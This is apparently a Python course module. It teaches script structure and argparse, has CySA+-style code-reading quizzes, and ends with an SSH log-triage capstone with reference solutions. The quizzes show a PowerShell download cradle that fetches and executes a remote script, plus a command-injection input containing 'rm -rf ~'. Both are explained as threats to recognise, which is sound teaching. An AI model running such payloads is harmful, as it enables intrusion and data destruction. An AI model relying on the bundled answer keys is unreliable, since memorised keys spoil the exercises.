"""Unit 14 - Building real tools: main(), command-line arguments, argparse, structure - plus a CySA+-style code-reading review and the capstone."""
from .course import Ex, Lesson, Unit, q
from . import data as D


def _authlog(r, n=None):
    ips = [D.public_ip(r) for _ in range(4)]
    users = ["root", "admin"] + D.users(r, 3)
    return "\n".join(D.auth_line(r, ok=r.random() > 0.55, who=r.choice(users), src=r.choice(ips)) for _ in range(n or r.randrange(8, 16))) + "\n"


# ------------------------------------------------------------------ 14.1 main()
L1 = Lesson("14.1", "Structuring a script: main()", """
A real tool is more than a few lines at the top level. The standard shape:

```python
\"\"\"failcount.py - count failed SSH logins per source IP.\"\"\"
import sys

THRESHOLD = 5                      # settings in CAPITALS at the top


def parse(line):
    \"\"\"Return (result, user, ip) from an SSH auth line.\"\"\"
    parts = line.split()
    return parts[3], parts[6], parts[8]


def main():
    counts = {}
    with open("auth.log", encoding="utf-8") as f:
        for line in f:
            if line.strip():
                result, user, ip = parse(line)
                if result == "Failed":
                    counts[ip] = counts.get(ip, 0) + 1
    for ip, n in sorted(counts.items()):
        if n >= THRESHOLD:
            print(ip, n)
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

- **Docstring** at the top says what the tool does.
- **Constants** (settings) in CAPITALS near the top, so they're easy to find and change.
- **Small functions** that each do one job, and a `main()` that ties them together.
- `if __name__ == "__main__":` runs `main()` only when the file is **run** - not when another script **imports** it to reuse `parse()`.
- `sys.exit(main())`: a tool's **exit code** tells other programs whether it worked (0 = success).
""", [
    Ex("14.1a", "write", "Give it a main()", "Restructure: write a function `count_failed(path)` that returns how many lines in the file contain `Failed`, and a `main()` that prints `failed: <n>` for `auth.log`. Call `main()` under `if __name__ == \"__main__\":`.",
       make=lambda r: {"log": _authlog(r)}, files=lambda v: {"auth.log": v["log"]},
       solution='def count_failed(path):\n    n = 0\n    with open(path, encoding="utf-8") as f:\n        for line in f:\n            if "Failed" in line:\n                n += 1\n    return n\n\n\ndef main():\n    print(f"failed: {count_failed(\'auth.log\')}")\n\n\nif __name__ == "__main__":\n    main()',
       probe='print("check:", count_failed("auth.log"))', hints=["count_failed returns the number; main() prints it.", 'if __name__ == "__main__": main()']),
    Ex("14.1b", "mcq", "Why __name__?", 'Another script does `from failcount import parse`. What does `if __name__ == "__main__":` change?',
       options=["main() doesn't run on import - only parse() is borrowed", "main() runs twice: once on import and once on start", "parse() can no longer be imported by other scripts",
                "Nothing - the check only matters when running on Linux"], answer=0,
       why='When a file is imported, its __name__ is its module name, not "__main__". So the tool only runs when started directly - other scripts can reuse its functions safely.'),
], key=["Docstring, CAPITAL constants, small functions, main()", 'if __name__ == "__main__": main() - runs only when started directly', "sys.exit(main()) returns an exit code (0 = OK)"])

# ------------------------------------------------------------------ 14.2 command-line arguments
L2 = Lesson("14.2", "Command-line arguments: sys.argv and argparse", """
Tools take their input from the command line: `python failcount.py auth.log --threshold 3`. The raw words are in `sys.argv`
(`sys.argv[0]` is the script's name):

```python
import sys
print(sys.argv)          # ['failcount.py', 'auth.log', '--threshold', '3']
```

Parsing that by hand gets messy fast. `argparse` does it properly - and writes `--help` for you:

```python
import argparse

p = argparse.ArgumentParser(description="Count failed SSH logins per IP.")
p.add_argument("logfile", help="path to the auth log")                       # required, by position
p.add_argument("-t", "--threshold", type=int, default=5, help="alert level")  # optional, with a default
p.add_argument("--json", action="store_true", help="output JSON")            # a True/False switch
args = p.parse_args()

print(args.logfile, args.threshold, args.json)
```

- Positional arguments are required; `--options` are optional.
- `type=int` converts for you - and rejects `--threshold abc` with a clear error.
- `action="store_true"` makes a flag: present = True, absent = False.

In these exercises the game runs your script **with arguments** - shown above the editor ("The game runs your script as ...").
""", [
    Ex("14.2a", "write", "Read sys.argv", "The game runs your script with two arguments: a host name and a port. Print `target: <host>:<port>` using `sys.argv`.",
       make=lambda r: {"h": D.host(r), "p": D.port(r)}, argv=lambda v: [v["h"], str(v["p"])],
       solution='import sys\n\nprint(f"target: {sys.argv[1]}:{sys.argv[2]}")', hints=["sys.argv[0] is the script; the arguments start at index 1.", 'print(f"target: {sys.argv[1]}:{sys.argv[2]}")']),
    Ex("14.2b", "write", "argparse basics", "Use `argparse`: a positional `logfile` and an optional `--keyword` (default `Failed`). Print how many lines of the log file contain the keyword.",
       make=lambda r: {"log": _authlog(r), "k": r.choice(["Failed", "Accepted", "root", None])}, files=lambda v: {"auth.log": v["log"]},
       argv=lambda v: ["auth.log"] + (["--keyword", v["k"]] if v["k"] else []),
       solution='import argparse\n\np = argparse.ArgumentParser()\np.add_argument("logfile")\np.add_argument("--keyword", default="Failed")\nargs = p.parse_args()\n\nn = 0\nwith open(args.logfile, encoding="utf-8") as f:\n    for line in f:\n        if args.keyword in line:\n            n += 1\nprint(n)',
       hints=['p.add_argument("logfile") and p.add_argument("--keyword", default="Failed").', "args = p.parse_args(), then use args.logfile and args.keyword."],
       cases=[{"k": None}, {"k": "root"}]),
    Ex("14.2c", "write", "Numbers and flags", "Use `argparse`: `--threshold` (an int, default 3) and a `--quiet` flag. The given `counts` dict maps IPs to failures. Print each IP at or over the threshold as `<ip> <n>` (sorted by IP) - unless `--quiet` is given, in which case print only how many there are.",
       make=lambda r: {"c": {D.public_ip(r): r.randrange(0, 12) for _ in range(5)}, "t": r.choice([None, 2, 5, 8]), "q": r.random() < 0.4},
       given=lambda v: f"counts = {q(v['c'])}", argv=lambda v: (["--threshold", str(v["t"])] if v["t"] else []) + (["--quiet"] if v["q"] else []),
       solution='import argparse\n\np = argparse.ArgumentParser()\np.add_argument("--threshold", type=int, default=3)\np.add_argument("--quiet", action="store_true")\nargs = p.parse_args()\n\n'
                'hits = sorted(ip for ip, n in counts.items() if n >= args.threshold)\nif args.quiet:\n    print(len(hits))\nelse:\n    for ip in hits:\n        print(ip, counts[ip])',
       hints=['type=int converts the value; action="store_true" makes a flag.', "Collect the IPs at/over the threshold, then print depending on args.quiet."],
       cases=[{"t": None, "q": False}, {"t": 5, "q": True}, {"t": 2, "q": False}]),
], key=["sys.argv[1:] are the arguments", 'argparse: add_argument("name") / add_argument("--opt", type=int, default=...)', 'action="store_true" for flags; args = p.parse_args()'])

# ------------------------------------------------------------------ 14.3 exam-style code reading
L3 = Lesson("14.3", "Reading code like the exam asks", """
CySA+ doesn't ask you to write code - it shows you a short script (Python, PowerShell or Bash) or a log-parsing one-liner and asks **what it
does**, **what it would find**, or **what's wrong with it**. Everything in this Academy prepares you for that. The method:

1. **Find the input.** What file, log, variable or argument does it read?
2. **Find the loop and the condition.** What is it looking for in each line or item?
3. **Find the output.** What does it print, write, block or send - and where?
4. **Name the purpose** in security terms: "it detects brute force", "it extracts IOCs", "it exfiltrates data to a remote server", "it's a
   port scanner".
5. **Check for red flags**: hard-coded credentials, disabled TLS verification, `eval`/`exec` on input, shell commands built from input,
   Base64 blobs being decoded and run, connections to odd hosts or ports.

The exercises here are exam-style: read the code, pick what it does. Take your time on each one - read it the way the method says.
""", [
    Ex("14.3a", "mcq", "What does it do?", "What is this script's purpose?\n\n```python\nimport re, collections\nhits = collections.Counter()\nfor line in open(\"access.log\"):\n    m = re.search(r\"^(\\S+) .* \\\"POST /wp-login.php\", line)\n    if m:\n        hits[m.group(1)] += 1\nfor ip, n in hits.items():\n    if n > 20:\n        print(\"block\", ip)\n```",
       options=["Detect IPs brute-forcing a WordPress login and list them for blocking", "Block every visitor to the WordPress site", "Count how many pages each user visited",
                "Delete failed WordPress login attempts from the log"], answer=0,
       why="It counts POSTs to /wp-login.php per source IP (the first field) and flags IPs with more than 20 - a brute-force detector for WordPress logins."),
    Ex("14.3b", "mcq", "Spot the red flag", "Which line of this script is the biggest security problem?\n\n```python\nimport os, sys\nhost = sys.argv[1]\nos.system(\"ping -c 1 \" + host)\n```",
       options=["os.system(...) - input like '8.8.8.8; rm -rf ~' runs an extra command", "import os - the os module gives scripts far too much power",
                "sys.argv[1] - reading command-line arguments is always unsafe", "ping -c 1 - a single ping can't prove that a host is up"], answer=0,
       why="Building a shell command from user input lets the input add its own commands. Use subprocess.run([\"ping\", \"-c\", \"1\", host]) (a list, no shell) and validate the host."),
    Ex("14.3c", "mcq", "Malicious or not?", "An EDR alert shows this PowerShell, decoded from `-EncodedCommand`. What is it doing?\n\n```powershell\n$c = New-Object Net.WebClient\n$d = $c.DownloadString('http://203.0.113.9/a.ps1')\nIEX $d\n```",
       options=["Downloading a remote script and running it in memory (a download cradle)", "Checking Microsoft's servers for pending Windows updates",
                "Uploading a local file to a web server for safekeeping", "Testing whether the internet connection is working properly"], answer=0,
       why="DownloadString fetches remote code and IEX (Invoke-Expression) executes it without touching disk - a classic malware 'download cradle'."),
    Ex("14.3d", "mcq", "What will it find?", "What does this Bash one-liner output?\n\n```bash\ngrep 'Failed password' /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr | head -5\n```",
       options=["The 5 source IPs with the most failed SSH logins, with counts", "The 5 most recent failed SSH logins, newest first",
                "5 users picked at random from the failed logins", "Every log line that contains a password, limited to 5"],
       answer=0, why="grep keeps failed logins, awk takes field 11 (the source IP in this log format), uniq -c counts each, sort -nr ranks them, head -5 keeps the top five."),
    Ex("14.3e", "mcq", "Fix the weakness", "This script calls a threat-intel API. What should change?\n\n```python\nimport requests\nAPI_KEY = \"9f8e7d6c5b4a\"\nr = requests.get(\"https://intel.example/api/ip/\" + ip, headers={\"key\": API_KEY}, verify=False)\n```",
       options=["Move the key out of the code and stop disabling certificate checks", "Switch to http:// so the request is simpler and faster",
                "Send the API key in the URL instead of in a header", "Nothing - verify=False only makes it faster, which is fine"], answer=0,
       why="Hard-coded secrets leak through source control and screenshots; verify=False disables TLS certificate validation, allowing man-in-the-middle attacks."),
    Ex("14.3f", "predict", "Trace a real-looking script", "Type exactly what this prints.",
       make=lambda r: {"l": [f"{D.public_ip(r) if r.random() < 0.6 else D.private_ip(r)} {r.choice(['200', '401', '403', '200'])}" for _ in range(5)]},
       code=lambda v: "lines = " + q(v["l"]) + "\nbad = {}\nfor line in lines:\n    ip, status = line.split()\n    if status in (\"401\", \"403\") and not ip.startswith((\"10.\", \"192.168.\", \"172.\")):\n        bad[ip] = bad.get(ip, 0) + 1\nprint(len(bad))\nprint(sorted(bad))"),
], key=["Input -> loop/condition -> output -> purpose -> red flags", "Red flags: hard-coded secrets, verify=False, eval/exec or shell commands built from input, decoded blobs being run",
        "Download cradle: download + execute in memory (IEX)"])

# ------------------------------------------------------------------ Capstone
def _cap_make(r):
    return {"log": _authlog(r, r.randrange(14, 26)), "t": r.choice([None, 2, 3, 4]), "top": r.choice([None, 2, 3]), "allow": r.random() < 0.5}


CAP = Ex("p14", "write", "Capstone: log-triage tool", """
Build a complete command-line triage tool - everything from the course in one script.

The game runs it as `python main.py auth.log [--threshold N] [--top N] [--allowlist allow.txt]` (see the exact command above the editor).

**Arguments** (argparse): positional `logfile`; `--threshold` int, default 3; `--top` int, default 3; `--allowlist` optional path to a
file of IPs (one per line) that must be ignored.

**Read** the log (SSH auth lines; skip blank and malformed lines - a valid line has at least 9 fields and `Failed`/`Accepted` as field 3).

**Print exactly:**

```
TRIAGE: auth.log
lines: 18 (skipped 0)
failed: 11  accepted: 7
top sources:
  203.0.113.9  5
  198.51.100.4 3
  ...
alerts:
  BRUTE FORCE 203.0.113.9 (5 failures)
  COMPROMISE? 198.51.100.4 -> alice
verdict: ESCALATE
```

- `lines`: valid lines read; `skipped`: non-blank lines that were malformed
- `top sources`: the `--top` IPs with the most failures (ties: IP ascending), each as `  {ip:<13}{n}`; allowlisted IPs are left out
- `alerts`, in this order, each section sorted by IP:
  - `BRUTE FORCE <ip> (<n> failures)` for every non-allowlisted IP with failures ≥ threshold
  - `COMPROMISE? <ip> -> <user>` for every non-allowlisted IP that had failures AND later an **Accepted** login (one line per IP, the user
    of its first Accepted login after a failure)
  - if neither kind exists, the single line `  none`
- `verdict`: `ESCALATE` if there's any COMPROMISE? alert, else `MONITOR` if any BRUTE FORCE, else `OK`
""", make=_cap_make, files=lambda v: dict({"auth.log": v["log"]}, **({"allow.txt": v["log"].split("\n")[0].split()[8] + "\n"} if v["allow"] else {})),
       argv=lambda v: ["auth.log"] + (["--threshold", str(v["t"])] if v["t"] else []) + (["--top", str(v["top"])] if v["top"] else []) + (["--allowlist", "allow.txt"] if v["allow"] else []),
       solution='"""Triage an SSH auth log: top attacking sources, brute force and possible compromise."""\nimport argparse\n\n\ndef parse(line):\n    parts = line.split()\n'
                '    if len(parts) < 9 or parts[3] not in ("Failed", "Accepted"):\n        raise ValueError("malformed")\n    return parts[3], parts[6], parts[8]\n\n\n'
                'def load_allow(path):\n    if not path:\n        return set()\n    with open(path, encoding="utf-8") as f:\n        return {line.strip() for line in f if line.strip()}\n\n\n'
                'def main():\n    p = argparse.ArgumentParser()\n    p.add_argument("logfile")\n    p.add_argument("--threshold", type=int, default=3)\n    p.add_argument("--top", type=int, default=3)\n'
                '    p.add_argument("--allowlist")\n    args = p.parse_args()\n    allow = load_allow(args.allowlist)\n    lines = skipped = failed = accepted = 0\n    fails = {}\n    compromise = {}\n'
                '    with open(args.logfile, encoding="utf-8") as f:\n        for raw in f:\n            if not raw.strip():\n                continue\n            try:\n                result, user, ip = parse(raw)\n'
                '            except ValueError:\n                skipped += 1\n                continue\n            lines += 1\n            if result == "Failed":\n                failed += 1\n'
                '                fails[ip] = fails.get(ip, 0) + 1\n            else:\n                accepted += 1\n                if ip in fails and ip not in compromise:\n                    compromise[ip] = user\n'
                '    print(f"TRIAGE: {args.logfile}")\n    print(f"lines: {lines} (skipped {skipped})")\n    print(f"failed: {failed}  accepted: {accepted}")\n    print("top sources:")\n'
                '    ranked = sorted(((ip, n) for ip, n in fails.items() if ip not in allow), key=lambda kv: (-kv[1], kv[0]))\n    for ip, n in ranked[:args.top]:\n        print(f"  {ip:<13}{n}")\n'
                '    brute = sorted(ip for ip, n in fails.items() if n >= args.threshold and ip not in allow)\n    comp = sorted(ip for ip in compromise if ip not in allow)\n    print("alerts:")\n'
                '    for ip in brute:\n        print(f"  BRUTE FORCE {ip} ({fails[ip]} failures)")\n    for ip in comp:\n        print(f"  COMPROMISE? {ip} -> {compromise[ip]}")\n'
                '    if not brute and not comp:\n        print("  none")\n    print("verdict: " + ("ESCALATE" if comp else "MONITOR" if brute else "OK"))\n\n\nif __name__ == "__main__":\n    main()',
       steps=["argparse: logfile, --threshold, --top, --allowlist", "parse(): return (result, user, ip) or raise ValueError for malformed lines", "load_allow(): a set of IPs, or an empty set",
              "One pass over the log: count lines/skipped/failed/accepted, failures per IP, and each IP's first Accepted login after a failure",
              "Print the header lines, the top sources, the alerts and the verdict", "Structure it with main() and if __name__ == \"__main__\":"],
       hints=["A dict compromise = {ip: user} filled when an Accepted line arrives for an IP already in fails (and not in compromise yet).",
              "sorted(..., key=lambda kv: (-kv[1], kv[0])) ranks by failures, then IP.", '"ESCALATE" if comp else "MONITOR" if brute else "OK" chains two choices.'],
       project=True,
       cases=[{"log": "d t sshd: Failed password for root from 1.1.1.1 port 1\nd t sshd: Failed password for root from 1.1.1.1 port 1\nd t sshd: Accepted password for bob from 1.1.1.1 port 1\nbroken line\n\n", "t": 2, "top": None, "allow": False},
              {"log": "d t sshd: Accepted password for bob from 2.2.2.2 port 1\n", "t": None, "top": None, "allow": False}])

UNIT = Unit(14, "Building real tools", "Structure with main(), take command-line arguments with argparse, read code the way the exam asks - then build the capstone.",
            [L1, L2, L3], CAP)
